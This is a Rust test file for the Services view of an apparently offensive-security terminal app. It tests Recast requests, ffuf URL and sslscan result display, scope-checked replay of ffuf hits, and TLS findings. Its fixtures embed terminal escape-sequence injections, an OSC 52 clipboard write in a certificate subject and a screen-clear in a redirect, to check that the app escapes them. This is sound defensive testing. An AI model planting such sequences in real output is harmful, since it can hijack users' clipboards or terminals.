//! HTTP(S) actions in Target › Services (S5): Send example request to
//! Recast (a preloaded tab, nothing sent, `^R`), ffuf URLs and sslscan
//! results under the service (loaded, shown escaped, refreshed when a job
//! ends, "unavailable" when unreadable), the replay of ffuf hits behind a
//! confirmation (visible while it runs, stopped after repeated failures),
//! and Create finding from a weak TLS result (prefilled, V3's path, no
//! confirm, `Alt+F`). Keyboard, mouse and snapshots; UX §15.14.

use std::time::{Duration, SystemTime, UNIX_EPOCH};

use hexe_core::assets::{
    CipherStrength, DiscoveredUrl, ServiceId, TlsCert, TlsCipher, TlsProtocol, TlsRecord, TlsResult,
};
use hexe_core::findings::Reference;
use hexe_core::jobs::{JobId, JobState, JobSummary};
use hexe_core::scope::{Scope, ScopeRule};
use hexe_core::tools::Decision;

use super::*;
use crate::engine::assets::AssetsReply;
use crate::menu::Entry;
use crate::tools::findings::source::SourceExchange;
use crate::tools::target::services::{fixture, render as svc_render, Key, Results};

const TLS_SVC: ServiceId = ServiceId(12);

fn services() -> Target {
    let mut t = Target {
        view: View::Services,
        ..Target::default()
    };
    let (hosts, svcs) = fixture::data();
    t.services.set_data(hosts, svcs);
    t.services.set_imports(fixture::imports());
    t
}

fn select_key(t: &mut Target, key: Key) {
    let i = t
        .services
        .rows()
        .iter()
        .position(|r| r.key == key)
        .unwrap_or_else(|| panic!("{key:?} not shown"));
    t.services.select(i);
}

/// The Services Target with 443/tcp (`ssl/http` on 192.0.2.10, named
/// www.example) expanded and selected.
fn on_tls() -> Target {
    let mut t = services();
    select_key(&mut t, Key::Service(TLS_SVC));
    t.services.expand();
    select_key(&mut t, Key::Service(TLS_SVC));
    t
}

fn at(mins: u64) -> SystemTime {
    UNIX_EPOCH + Duration::from_secs(1_793_527_200 + mins * 60)
}

fn url(path: &str, status: u16, redirect: Option<&str>) -> DiscoveredUrl {
    DiscoveredUrl {
        import_id: None,
        id: 0,
        service_id: TLS_SVC,
        url: format!("https://www.example{path}"),
        status: Some(status),
        length: Some(169),
        words: None,
        lines: None,
        content_type: None,
        redirect: redirect.map(str::to_owned),
        job_id: Some(JobId(6)),
        first_seen: at(10),
        last_seen: at(10),
    }
}

pub(super) fn weak_tls() -> TlsRecord {
    let mut r = TlsResult {
        host: "www.example".into(),
        port: Some(443),
        protocols: vec![
            TlsProtocol {
                name: "TLSv1.0".into(),
                enabled: true,
            },
            TlsProtocol {
                name: "TLSv1.2".into(),
                enabled: true,
            },
        ],
        ciphers: vec![TlsCipher {
            protocol: "TLSv1.0".into(),
            name: "DES-CBC3-SHA".into(),
            bits: Some(112),
            strength: CipherStrength::Medium,
            preferred: false,
        }],
        cert: Some(TlsCert {
            subject: Some("www.example\u{1b}]52;c;aGk=\u{7}".into()),
            issuer: Some("Example CA".into()),
            key_type: Some("RSA".into()),
            key_bits: Some(1024),
            self_signed: Some(true),
            ..TlsCert::default()
        }),
        ..TlsResult::default()
    };
    r.assess();
    TlsRecord {
        id: 1,
        job_id: JobId(7),
        service_id: TLS_SVC,
        at: at(20),
        result: r,
    }
}

pub(super) fn results() -> Results {
    Results {
        urls: vec![
            url("/admin", 301, Some("https://www.example/admin/\u{1b}[2J")),
            url("/robots.txt", 200, None),
        ],
        tls: vec![weak_tls()],
        ..Results::default()
    }
}

fn texts(t: &Target, width: u16) -> Vec<String> {
    svc_render::detail_lines(t, width)
        .iter()
        .map(|l| l.text())
        .collect()
}

fn dialog(reqs: &[AppRequest]) -> &crate::dialog::Dialog {
    reqs.iter()
        .find_map(|r| match r {
            AppRequest::Confirm(d) => Some(d.as_ref()),
            _ => None,
        })
        .unwrap_or_else(|| panic!("no dialog in {reqs:?}"))
}

fn answer(t: &mut Target, api: &Fake, id: crate::dialog::DialogId, yes: bool) -> Vec<AppRequest> {
    let mut cx = cx_at(Instant::now());
    t.on_dialog_with(id, yes, Some(api), &mut cx);
    cx.take_requests()
}

fn item<'a>(m: &'a crate::menu::Menu, label: &str) -> &'a Entry {
    m.entries()
        .iter()
        .find(|e| e.label() == label)
        .unwrap_or_else(|| panic!("{label} not in the menu"))
}

// ---- send example request ---------------------------------------------------

#[test]
fn example_request_opens_a_recast_tab_and_sends_nothing() {
    let api = Fake::default();
    let mut t = on_tls();
    for a in [
        Action::Target(TargetCmd::ServicesExampleRequest),
        Action::SendToRecast,
    ] {
        let reqs = act(&mut t, &api, a);
        // L7: through the session-template builder (the engine pins it to
        // the scanned address again from the host, the name only in Host
        // and SNI; core tests cover that).
        let [AppRequest::Run(run)] = reqs.as_slice() else {
            panic!("{reqs:?}");
        };
        let Action::SendUrlToRecast { url, host_id } = run.as_ref() else {
            panic!("{run:?}");
        };
        assert_eq!(url, "https://www.example/");
        assert_eq!(*host_id, hexe_core::assets::HostId(1));
    }
    // Nothing went to the engine: Recast only opens a tab (rule 9).
    assert!(!api
        .calls()
        .iter()
        .any(|c| matches!(c, Call::JobsSubmit(..) | Call::AssetsReplay(_))));
    // 80/tcp: plain http, no default port in Host.
    select_key(&mut t, Key::Service(ServiceId(11)));
    let reqs = act(&mut t, &api, Action::SendToRecast);
    let [AppRequest::Run(run)] = reqs.as_slice() else {
        panic!("{reqs:?}");
    };
    assert!(
        matches!(run.as_ref(), Action::SendUrlToRecast { url, .. } if url == "http://www.example/")
    );
    // ssh is not HTTP.
    select_key(&mut t, Key::Service(ServiceId(10)));
    let reqs = act(&mut t, &api, Action::SendToRecast);
    assert_eq!(toasts(&reqs), ["Not an HTTP service"]);
}

#[test]
fn ctrl_r_in_the_real_app_opens_recast_without_sending() {
    // ST0.b: classic-only, delete with the classic shell (Services view; the lens draws Map › surface, map.md §1)
    let mut t = on_tls();
    t.services_panes.set_focus(SVC_TREE);
    let mut app = classic_app_with(t, 120, 40);
    app.keys("ctrl+r");
    // L7: the template is built by the engine, absent in this harness;
    // what matters here is that nothing is sent and the tool stays.
    assert!(
        app.toast().contains("engine is still starting"),
        "{}",
        app.toast()
    );
    assert_eq!(app.active(), ToolId::Target, "never switches tools");
}

// ---- the menu -----------------------------------------------------------------

#[test]
fn the_menu_offers_s5_rows_with_short_explained_reasons() {
    let api = Fake::default();
    let mut t = on_tls();
    t.sync(Some(&api), Instant::now());
    let m = t.services_menu();
    let ex = item(&m, "Send example request to Recast");
    assert!(ex.enabled());
    // Built from Send to Recast, so the key column shows `^R` (#3).
    assert!(matches!(ex, Entry::Item(i) if i.action == Action::SendToRecast));
    // Run scan profile is gone until H1 (#2).
    assert!(!m
        .entries()
        .iter()
        .any(|e| e.label().contains("scan profile")));
    assert!(!TargetCmd::all()
        .into_iter()
        .any(|c| c.meta().0.contains("scan_profile")));
    // Results not loaded yet.
    assert_eq!(
        item(&m, REPLAY_ROW).reason(),
        Some(svc_menu_reason::LOADING)
    );
    t.services.set_results(TLS_SVC, Results::default());
    let m = t.services_menu();
    assert_eq!(
        item(&m, REPLAY_ROW).reason(),
        Some(svc_menu_reason::NO_URLS)
    );
    assert_eq!(item(&m, TLS_ROW).reason(), Some(svc_menu_reason::NO_TLS));
    // Disabled result rows stay reachable and explain by running (#1).
    for label in [REPLAY_ROW, TLS_ROW] {
        assert!(item(&m, label).selectable(), "{label}");
    }
    let tls = item(&m, TLS_ROW);
    assert!(matches!(tls, Entry::Item(i)
        if i.action == Action::Findings(crate::action::FindingsCmd::CreateFrom)));
    let reqs = act(&mut t, &api, Action::Target(TargetCmd::ServicesReplayHits));
    assert_eq!(toasts(&reqs), ["No URLs to replay · run ffuf first"]);
    let reqs = act(&mut t, &api, Action::Target(TargetCmd::ServicesTlsFinding));
    assert_eq!(toasts(&reqs), ["No TLS scan yet · run sslscan first"]);
    t.services.set_results(
        TLS_SVC,
        Results {
            tls: vec![TlsRecord {
                result: TlsResult::default(),
                ..weak_tls()
            }],
            ..Results::default()
        },
    );
    let m = t.services_menu();
    assert_eq!(item(&m, TLS_ROW).reason(), Some(svc_menu_reason::TLS_FINE));
    t.services.set_results(TLS_SVC, results());
    let m = t.services_menu();
    assert!(item(&m, REPLAY_ROW).enabled());
    assert!(item(&m, TLS_ROW).enabled());
    // Every row is a palette action.
    for c in [
        TargetCmd::ServicesExampleRequest,
        TargetCmd::ServicesReplayHits,
        TargetCmd::ServicesTlsFinding,
    ] {
        assert!(TargetCmd::all().contains(&c));
    }
    // ssh: not HTTP.
    select_key(&mut t, Key::Service(ServiceId(10)));
    let m = t.services_menu();
    assert_eq!(
        item(&m, "Send example request to Recast").reason(),
        Some(crate::tools::target::services::menu::NOT_HTTP)
    );
}

/// §15.12 #1 / §15.14 #1: every right-column reason fits 19 cells.
#[test]
fn every_result_row_reason_fits_19_cells() {
    use crate::tools::target::services::menu as m;
    let t = on_tls();
    let svc = t.services.selection().1.cloned().unwrap();
    let weak_free = Results {
        tls: vec![TlsRecord {
            result: TlsResult::default(),
            ..weak_tls()
        }],
        ..Results::default()
    };
    let broken = Results {
        error: Some("disk I/O error".into()),
        ..Results::default()
    };
    let cases = [
        (None, false),
        (Some(Results::default()), false),
        (Some(weak_free), false),
        (Some(broken), false),
        (Some(results()), true),
    ];
    for (r, replaying) in &cases {
        for e in m::result_rows(&svc, r.as_ref(), *replaying) {
            if let Some(why) = e.reason() {
                assert!(crate::ui::width(why) <= 19, "{why}");
            }
        }
    }
    for why in [
        m::NO_URLS,
        m::NO_TLS,
        m::TLS_FINE,
        m::UNAVAILABLE,
        m::REPLAYING,
        m::LOADING,
        m::NOT_HTTP,
        // §15.15 F13: S3's `Run ▸` reasons share the column.
        crate::tools::target::run::NO_ENGINE,
        crate::tools::target::run::CHECKING,
        // §16.1 F6: S6's credential reasons.
        crate::tools::target::run::NO_KEYCHAIN,
        crate::tools::target::run::NEEDS_CREDENTIALS,
        crate::tools::target::run::PICK_A_CREDENTIAL,
        crate::tools::target::run::CREDENTIAL_UNUSABLE,
        // §15.17 #2: S7's kind-naming reasons.
        crate::tools::target::run::NEEDS_HASH,
        crate::tools::target::run::NEEDS_PASSWORD,
        crate::tools::target::run::NEEDS_TOKEN,
        crate::tools::target::run::NEEDS_KEY_FILE,
    ] {
        assert!(crate::ui::width(why) <= 19, "{why}");
    }
}

/// §15.14 #4: a failed results read never reads as "nothing found".
#[test]
fn unreadable_results_say_unavailable_everywhere() {
    let api = Fake::default();
    let mut t = on_tls();
    t.services.set_results(
        TLS_SVC,
        Results {
            error: Some("database is locked".into()),
            ..Results::default()
        },
    );
    let m = t.services_menu();
    assert_eq!(
        item(&m, REPLAY_ROW).reason(),
        Some(svc_menu_reason::UNAVAILABLE)
    );
    assert_eq!(
        item(&m, TLS_ROW).reason(),
        Some(svc_menu_reason::UNAVAILABLE)
    );
    assert_eq!(
        svc_render::group_note(
            &t.services,
            TLS_SVC,
            crate::tools::target::services::Group::Urls
        ),
        " · unavailable"
    );
    let reqs = act(&mut t, &api, Action::Target(TargetCmd::ServicesReplayHits));
    assert_eq!(
        toasts(&reqs),
        ["Can't read this service's results · database is locked"]
    );
    let reqs = act(&mut t, &api, Action::Target(TargetCmd::ServicesTlsFinding));
    assert_eq!(toasts(&reqs), ["Can't read this service's results"]);
}

/// §15.14 #5: Job runs and Findings do not claim `none yet`.
#[test]
fn unwired_groups_point_elsewhere() {
    use crate::tools::target::services::Group;
    let t = on_tls();
    assert_eq!(
        svc_render::group_note(&t.services, TLS_SVC, Group::Jobs),
        " · see Tools"
    );
    assert_eq!(
        svc_render::group_note(&t.services, TLS_SVC, Group::Findings),
        " · see Findings"
    );
}

/// §15.15 #1: no group's detail claims "none yet" either; Job runs and
/// Findings point elsewhere and wrap at a hang of 2 in the 80×24 pane.
#[test]
fn group_details_never_claim_none_yet() {
    use crate::tools::target::services::Group;
    let mut t = on_tls();
    for g in Group::ALL {
        select_key(&mut t, Key::Group(TLS_SVC, g));
        for width in [30, 80] {
            let joined = texts(&t, width).join("\n");
            for bad in ["none yet", "No job runs yet", "No findings yet"] {
                assert!(!joined.contains(bad), "{g:?} @{width}: {joined}");
            }
        }
    }
    for (g, to) in [(Group::Jobs, "Tools"), (Group::Findings, "Findings")] {
        select_key(&mut t, Key::Group(TLS_SVC, g));
        let wide = texts(&t, 80);
        assert!(wide.iter().any(|l| l == g.label()), "{wide:?}");
        assert!(
            wide.contains(&format!("  Not listed here yet · see {to}")),
            "{wide:?}"
        );
        // Narrower than the note: it wraps under its text, not at column 0.
        let narrow = texts(&t, 30);
        let i = narrow
            .iter()
            .position(|l| l.starts_with("  Not listed"))
            .expect("the note");
        let rest = &narrow[i + 1];
        assert!(rest.starts_with("  ") && rest.contains(to), "{narrow:?}");
    }
}

const REPLAY_ROW: &str = "Replay ffuf hits through hexe…";
const TLS_ROW: &str = "Create finding from TLS result";

mod svc_menu_reason {
    pub use crate::tools::target::services::menu::{
        LOADING, NO_TLS, NO_URLS, TLS_FINE, UNAVAILABLE,
    };
}

// ---- results ------------------------------------------------------------------

#[test]
fn results_load_show_escaped_and_refresh_when_a_job_ends() {
    let api = Fake::default();
    let mut t = on_tls();
    t.sync(Some(&api), Instant::now());
    assert!(api.calls().contains(&Call::AssetsResults(TLS_SVC)));
    // While loading, the URLs row says so.
    assert_eq!(
        svc_render::group_note(
            &t.services,
            TLS_SVC,
            crate::tools::target::services::Group::Urls
        ),
        " · loading…"
    );
    let req = {
        let calls = api.calls();
        let i = calls
            .iter()
            .position(|c| *c == Call::AssetsResults(TLS_SVC))
            .unwrap();
        api.next.get() - u64::try_from(calls.len()).unwrap() + u64::try_from(i + 1).unwrap()
    };
    let r = results();
    notice(
        &mut t,
        &api,
        EngineNotice::Assets {
            request: req,
            result: Ok(AssetsReply::Results {
                service: TLS_SVC,
                urls: r.urls.clone(),
                tls: r.tls.clone(),
                smb: Vec::new(),
                tally: None,
            }),
        },
    );
    assert_eq!(t.services.results(TLS_SVC), Some(&r));
    assert_eq!(
        svc_render::group_note(
            &t.services,
            TLS_SVC,
            crate::tools::target::services::Group::Urls
        ),
        " · 2"
    );
    // Service detail: the TLS scan, escaped, with the finding button.
    let lines = texts(&t, 80);
    let joined = lines.join("\n");
    assert!(joined.contains("TLS scan\nLast run    job #7"), "{joined}");
    assert!(joined.contains("TLSv1.0 TLSv1.2"), "{joined}");
    assert!(
        joined.contains("www.example\\x1b]52;c;aGk=\\x07"),
        "{joined}"
    );
    assert!(!joined.contains('\u{1b}'));
    assert!(joined.contains("Medium Weak cipher"), "{joined}");
    // The severity word alone carries the theme's severity token (#6).
    let sev = svc_render::detail_lines(&t, 80)
        .into_iter()
        .flat_map(|l| l.spans)
        .find(|(_, r)| matches!(r, svc_render::Role::Severity(_)))
        .expect("a severity span");
    assert_eq!(sev.0, "Medium");
    assert!(joined.contains(svc_render::TLS_FINDING_BUTTON), "{joined}");
    assert!(joined.contains("2 found by ffuf"), "{joined}");
    // The URLs row lists paths, escaped, with the replay button.
    select_key(
        &mut t,
        Key::Group(TLS_SVC, crate::tools::target::services::Group::Urls),
    );
    let joined = texts(&t, 80).join("\n");
    assert!(joined.contains("URLs (2)"), "{joined}");
    assert!(joined.contains("301      169  /admin"), "{joined}");
    assert!(
        joined.contains("→ https://www.example/admin/\\x1b[2J"),
        "{joined}"
    );
    assert!(joined.contains(svc_render::REPLAY_BUTTON), "{joined}");
    assert!(!joined.contains('\u{1b}'));

    // A finished job on the service makes it read them again.
    api.clear();
    let job = JobSummary {
        id: JobId(8),
        action_id: "tls.sslscan".into(),
        action_version: 0,
        label: "sslscan".into(),
        tool: "sslscan".into(),
        target: "www.example:443".into(),
        hosts: vec!["192.0.2.10".into()],
        state: JobState::Done,
        queued: at(30),
        started: Some(at(30)),
        ended: Some(at(31)),
        exit_code: Some(0),
        signal: None,
        timed_out: false,
        display_command: "sslscan --xml=- www.example:443".into(),
        scope_decision: Decision::Allowed,
        scope_override: None,
        results: 1,
        truncated: false,
        error: None,
        lines: 0,
        host_id: None,
        service_id: Some(TLS_SVC),
        rerunnable: true,
        import: None,
        urls: None,
    };
    notice(&mut t, &api, EngineNotice::JobChanged(Box::new(job)));
    assert!(api.calls().contains(&Call::AssetsResults(TLS_SVC)));
}

// ---- replay -------------------------------------------------------------------

#[test]
fn replay_asks_first_then_the_engine_sends_and_it_toasts() {
    let api = Fake::default();
    let mut t = on_tls();
    let mut r = results();
    r.urls.push(DiscoveredUrl {
        url: "http://198.51.100.7/x".into(),
        ..url("/x", 200, None)
    });
    t.services.set_results(TLS_SVC, r);
    // No include rule: nothing is in scope, nothing to replay.
    let reqs = act(&mut t, &api, Action::Target(TargetCmd::ServicesReplayHits));
    assert_eq!(toasts(&reqs), ["Nothing to replay · 3 not in scope"]);
    // www.example in scope: two go, one is skipped.
    *api.scope.borrow_mut() = Scope::new().include(ScopeRule::host("www.example").unwrap());
    let reqs = act(&mut t, &api, Action::Target(TargetCmd::ServicesReplayHits));
    let d = dialog(&reqs);
    assert_eq!(d.title, "Replay 2 ffuf hits through hexe?");
    assert_eq!(
        d.message,
        [
            "hexe sends a GET to each every 250 ms (about 1 s)",
            "Real traffic with your session goes to https://www.example",
            "Responses show in Logger as tool:ffuf",
            "Skipped: 1 not in scope, 0 excluded",
        ]
    );
    let id = d.id;
    // Cancel: nothing is sent.
    answer(&mut t, &api, id, false);
    assert!(!api.calls().contains(&Call::AssetsReplay(TLS_SVC)));
    let reqs = act(&mut t, &api, Action::Target(TargetCmd::ServicesReplayHits));
    let id = dialog(&reqs).id;
    let reqs = answer(&mut t, &api, id, true);
    assert_eq!(toasts(&reqs), ["Replaying ffuf hits · Logger shows them"]);
    assert_eq!(api.calls().last(), Some(&Call::AssetsReplay(TLS_SVC)));
    let req = api.next.get();
    // One replay per service at a time: asking again while it runs only
    // says so.
    let reqs = act(&mut t, &api, Action::Target(TargetCmd::ServicesReplayHits));
    assert_eq!(toasts(&reqs), ["Already replaying this service's hits"]);
    // ...and shows it: the row, the menu and the button (#7).
    assert_eq!(
        svc_render::group_note(
            &t.services,
            TLS_SVC,
            crate::tools::target::services::Group::Urls
        ),
        " · 3 · replaying…"
    );
    // L7 (S5 fold F1): the row and the button stop it.
    let m = t.services_menu();
    assert!(m.entries().iter().all(|e| e.label() != REPLAY_ROW));
    assert!(item(&m, "Stop replaying ffuf hits").enabled());
    select_key(
        &mut t,
        Key::Group(TLS_SVC, crate::tools::target::services::Group::Urls),
    );
    let lines = svc_render::detail_lines(&t, 80);
    let stop = lines
        .iter()
        .find(|l| l.text().contains(svc_render::REPLAYING_BUTTON))
        .unwrap_or_else(|| panic!("no replaying line"));
    assert!(stop.text().contains(svc_render::STOP_BUTTON));
    assert_eq!(
        stop.button,
        Some(Action::Target(TargetCmd::ServicesStopReplay))
    );
    select_key(&mut t, Key::Service(TLS_SVC));
    let reqs = notice(
        &mut t,
        &api,
        EngineNotice::Assets {
            request: req,
            result: Ok(AssetsReply::Replayed {
                service: TLS_SVC,
                report: hexe_core::actions::ReplayReport {
                    sent: 2,
                    failed: 0,
                    out_of_scope: 0,
                    cancelled: false,
                    gave_up: false,
                    history_ids: Vec::new(),
                },
                skipped: 1,
                session: 0,
            }),
        },
    );
    assert_eq!(toasts(&reqs), ["Replayed 2 · 1 skipped · Logger"]);
    assert!(!t.services.is_replaying(TLS_SVC));

    // A host that stopped answering: the engine gave up (#7).
    let reqs = act(&mut t, &api, Action::Target(TargetCmd::ServicesReplayHits));
    let id = dialog(&reqs).id;
    answer(&mut t, &api, id, true);
    let req = api.next.get();
    let reqs = notice(
        &mut t,
        &api,
        EngineNotice::Assets {
            request: req,
            result: Ok(AssetsReply::Replayed {
                service: TLS_SVC,
                report: hexe_core::actions::ReplayReport {
                    sent: 1,
                    failed: 5,
                    gave_up: true,
                    ..Default::default()
                },
                skipped: 0,
                session: 0,
            }),
        },
    );
    assert_eq!(
        toasts(&reqs),
        ["Replay stopped · 5 failures in a row · sent 1 · Logger"]
    );
}

/// L7: "Replay with session" is ticked by default (`[target]
/// url_template = "session"`), reaches the engine when ticked, and a
/// running replay can be stopped; the stopped reply says so.
#[test]
fn replay_with_session_and_stop() {
    let api = Fake::default();
    let mut t = on_tls();
    t.services.set_results(TLS_SVC, results());
    *api.scope.borrow_mut() = Scope::new().include(ScopeRule::host("www.example").unwrap());
    let reqs = act(&mut t, &api, Action::Target(TargetCmd::ServicesReplayHits));
    let d = dialog(&reqs);
    assert!(d.checked(), "ticked by default");
    assert_eq!(
        d.check.as_ref().map(|c| c.label.as_str()),
        Some("Send my session (Cookie/Authorization) with each request")
    );
    let mut cx = cx_at(Instant::now());
    t.on_dialog_with_checked(d.id, true, true, Some(&api), &mut cx);
    assert_eq!(
        toasts(&cx.take_requests()),
        ["Replaying with session · Logger shows them"]
    );
    assert_eq!(
        api.calls().last(),
        Some(&Call::AssetsReplaySession(TLS_SVC))
    );
    let req = api.next.get();
    let reqs = act(&mut t, &api, Action::Target(TargetCmd::ServicesStopReplay));
    assert_eq!(toasts(&reqs), ["Stopping the replay…"]);
    assert_eq!(api.calls().last(), Some(&Call::AssetsStopReplay(TLS_SVC)));
    let reqs = notice(
        &mut t,
        &api,
        EngineNotice::Assets {
            request: req,
            result: Ok(AssetsReply::Replayed {
                service: TLS_SVC,
                report: hexe_core::actions::ReplayReport {
                    sent: 1,
                    cancelled: true,
                    ..Default::default()
                },
                skipped: 0,
                session: 1,
            }),
        },
    );
    assert_eq!(toasts(&reqs), ["Stopped · sent 1 · Logger"]);
    assert!(!t.services.is_replaying(TLS_SVC));
    // Nothing runs now: Stop says so.
    let reqs = act(&mut t, &api, Action::Target(TargetCmd::ServicesStopReplay));
    assert_eq!(toasts(&reqs), ["No replay runs for this service"]);
    // `url_template = "plain"` leaves it unticked.
    t.url_template = hexe_core::recast::template::TemplateMode::Plain;
    let reqs = act(&mut t, &api, Action::Target(TargetCmd::ServicesReplayHits));
    assert!(!dialog(&reqs).checked());
    // A finished replay with session says so.
    let mut cx = cx_at(Instant::now());
    t.on_dialog_with_checked(dialog(&reqs).id, true, true, Some(&api), &mut cx);
    let req = api.next.get();
    let reqs = notice(
        &mut t,
        &api,
        EngineNotice::Assets {
            request: req,
            result: Ok(AssetsReply::Replayed {
                service: TLS_SVC,
                report: hexe_core::actions::ReplayReport {
                    sent: 3,
                    ..Default::default()
                },
                skipped: 0,
                session: 3,
            }),
        },
    );
    assert_eq!(toasts(&reqs), ["Replayed 3 with session · Logger"]);
}

/// 10 000 stored hits on www.example, one in scope rule for it.
fn many_hits(t: &mut Target, api: &Fake, n: usize) {
    let mut urls: Vec<_> = (0..n).map(|i| url(&format!("/p{i}"), 200, None)).collect();
    urls.push(DiscoveredUrl {
        url: "http://198.51.100.7/x".into(),
        ..url("/x", 200, None)
    });
    t.services.set_results(
        TLS_SVC,
        Results {
            urls,
            ..Results::default()
        },
    );
    *api.scope.borrow_mut() = Scope::new().include(ScopeRule::host("www.example").unwrap());
}

/// §15.14 #7: the confirm states the length and what the cap leaves out.
#[test]
fn replay_confirm_estimates_and_explains_the_cap() {
    let api = Fake::default();
    let mut t = on_tls();
    many_hits(&mut t, &api, 10_000);
    let reqs = act(&mut t, &api, Action::Target(TargetCmd::ServicesReplayHits));
    let d = dialog(&reqs);
    assert_eq!(d.title, "Replay 500 ffuf hits through hexe?");
    assert_eq!(
        d.message[0],
        "hexe sends a GET to each every 250 ms (about 2 min)"
    );
    // L7 UX review 2: the session line stays; Logger gives way.
    assert_eq!(
        d.message[1],
        "Real traffic with your session goes to https://www.example"
    );
    assert_eq!(d.message[2], "Skipped: 1 not in scope, 0 excluded");
    assert_eq!(d.message[3], "Not sent: 9 500 over the 500 cap");
    assert_eq!(d.message.len(), 4);
}

// ---- create finding -------------------------------------------------------------

#[test]
fn tls_finding_is_prefilled_and_created_without_a_confirm() {
    let api = Fake::default();
    let mut t = on_tls();
    t.services.set_results(
        TLS_SVC,
        Results {
            tls: vec![TlsRecord {
                result: TlsResult::default(),
                ..weak_tls()
            }],
            ..Results::default()
        },
    );
    let reqs = act(&mut t, &api, Action::Target(TargetCmd::ServicesTlsFinding));
    assert_eq!(toasts(&reqs), ["The last TLS scan found nothing weak"]);
    assert_eq!(
        t.finding_source().err(),
        Some("the last TLS scan found nothing weak")
    );
    t.services.set_results(TLS_SVC, results());
    // V3's path (#8): the palette entry and the button create at once.
    let reqs = act(&mut t, &api, Action::Target(TargetCmd::ServicesTlsFinding));
    let [AppRequest::CreateFinding(src)] = reqs.as_slice() else {
        panic!("{reqs:?}");
    };
    assert!(matches!(
        src.exchange,
        SourceExchange::Job { job_id: 7, .. }
    ));
    let draft = src.draft("tester");
    assert_eq!(draft.title, "Weak TLS configuration on 192.0.2.10:443");
    assert_eq!(draft.author, "tester");
    assert!(draft.references.contains(&Reference::Cwe(326)));
    assert!(draft.references.contains(&Reference::Cwe(327)));
    assert_eq!(draft.assets[0].service_ref.as_deref(), Some("12"));
    assert_eq!(draft.assets[0].scheme.as_deref(), Some("https"));
    // ...and the tool's finding source is the same draft (`Alt+F`).
    let same = t.finding_source().unwrap();
    assert_eq!(same.draft("tester").title, draft.title);
}

#[test]
fn alt_f_in_services_records_the_tls_result() {
    // ST0.b: classic-only, delete with the classic shell (Services view; the lens draws Map › surface, map.md §1)
    let mut t = on_tls();
    t.services.set_results(TLS_SVC, results());
    t.services_panes.set_focus(SVC_TREE);
    let mut app = classic_app_with(t, 120, 40);
    app.keys("alt+f");
    assert!(
        !app.toast().contains("Nothing to record"),
        "{}",
        app.toast()
    );
    assert_eq!(app.active(), ToolId::Target, "never switches tools");
}

// ---- mouse and snapshots ---------------------------------------------------------

#[test]
fn the_detail_buttons_and_the_menu_work_by_mouse() {
    // ST0.b: classic-only, delete with the classic shell (Services view; the lens draws Map › surface, map.md §1)
    let mut t = on_tls();
    t.services.set_results(TLS_SVC, results());
    let mut app = classic_app_with(t, 120, 40);
    let (x, y) = app.find_text(svc_render::TLS_FINDING_BUTTON);
    app.click(x + 2, y);
    assert!(!app
        .screen()
        .contains("Create a finding from this TLS result?"));
    assert!(
        !app.toast().contains("Nothing to record"),
        "{}",
        app.toast()
    );
    // Right click on the service row: the S5 rows are there, once each.
    let (x, y) = app.find_text("443/tcp");
    app.right_click(x, y);
    let screen = app.screen();
    assert!(
        screen.contains("Send example request to Recast"),
        "{screen}"
    );
    assert!(!screen.contains("Run scan profile"), "{screen}");
    let Some(crate::app::Overlay::Menu(m)) = &app.state.overlay else {
        panic!("no menu");
    };
    let labels: Vec<&str> = m.entries().iter().map(Entry::label).collect();
    // The tool's own finding row replaces the app's pair (no duplicate).
    assert_eq!(
        labels
            .iter()
            .filter(|l| l.starts_with("Create finding"))
            .count(),
        1,
        "{labels:?}"
    );
    assert!(!labels.contains(&"Add as evidence to…"), "{labels:?}");
    assert!(labels.contains(&TLS_ROW), "{labels:?}");
}

#[test]
fn snapshots_s5() {
    // ST0.b: classic-only, delete with the classic shell (Services view; the lens draws Map › surface, map.md §1)
    for (w, h) in [(80, 24), (200, 60)] {
        let mut t = on_tls();
        t.services.set_observations(TLS_SVC, Vec::new());
        t.services.set_results(TLS_SVC, results());
        let mut app = classic_app_with(t, w, h);
        app.settle();
        assert!(!app.screen().contains('\u{1b}'));
        assert_screen!(app, "target_services_s5_tls");
        let mut t = on_tls();
        t.services.set_results(TLS_SVC, results());
        select_key(
            &mut t,
            Key::Group(TLS_SVC, crate::tools::target::services::Group::Urls),
        );
        let mut app = classic_app_with(t, w, h);
        app.settle();
        assert_screen!(app, "target_services_s5_urls");
    }
}

/// On 443/tcp with a replay of its hits running.
fn replaying(api: &Fake) -> Target {
    let mut t = on_tls();
    t.services.set_results(TLS_SVC, results());
    *api.scope.borrow_mut() = Scope::new().include(ScopeRule::host("www.example").unwrap());
    let reqs = act(&mut t, api, Action::Target(TargetCmd::ServicesReplayHits));
    let id = dialog(&reqs).id;
    answer(&mut t, api, id, true);
    assert!(t.services.is_replaying(TLS_SVC));
    t
}

/// §15.14 #10: the common menu (no ffuf, no sslscan yet), the replay
/// confirm with skipped and over-cap lines, and a replay in flight, at
/// the smallest size.
#[test]
fn snapshots_s5_80x24() {
    // ST0.b: classic-only, delete with the classic shell (Services view; the lens draws Map › surface, map.md §1)
    let mut t = on_tls();
    t.services.set_results(TLS_SVC, Results::default());
    t.services_panes.set_focus(SVC_TREE);
    let mut app = classic_app_with(t, 80, 24);
    app.keys("alt+m");
    app.settle();
    assert_screen!(app, "target_services_s5_menu_empty");

    let api = Fake::default();
    let mut t = on_tls();
    many_hits(&mut t, &api, 600);
    let reqs = act(&mut t, &api, Action::Target(TargetCmd::ServicesReplayHits));
    let d = dialog(&reqs).clone();
    let mut app = classic_app_with(t, 80, 24);
    app.request(AppRequest::Confirm(Box::new(d)));
    app.settle();
    assert_screen!(app, "target_services_s5_replay_confirm");

    // In flight: the URLs row and its detail, then the menu.
    let api = Fake::default();
    let mut t = replaying(&api);
    select_key(
        &mut t,
        Key::Group(TLS_SVC, crate::tools::target::services::Group::Urls),
    );
    t.services_panes.set_focus(SVC_TREE);
    let mut app = classic_app_with(t, 80, 24);
    app.settle();
    assert_screen!(app, "target_services_s5_replaying");
    let mut t = replaying(&api);
    t.services_panes.set_focus(SVC_TREE);
    let mut app = classic_app_with(t, 80, 24);
    app.keys("alt+m");
    app.settle();
    assert_screen!(app, "target_services_s5_replaying_menu");
}
// ---- playtest I2 / I3: certificate names and the hosts-file copies -----------

/// [`results`] whose certificate has `subject` and `alt` names.
fn named_results(subject: &str, alt: &str) -> Results {
    let mut rec = weak_tls();
    if let Some(c) = rec.result.cert.as_mut() {
        c.subject = Some(subject.to_owned());
        c.alt_names = Some(alt.to_owned());
    }
    Results {
        tls: vec![rec],
        ..Results::default()
    }
}

fn copied(reqs: &[AppRequest]) -> Vec<(String, &'static str)> {
    reqs.iter()
        .filter_map(|r| match r {
            AppRequest::Copy { text, what } => Some((text.clone(), *what)),
            _ => None,
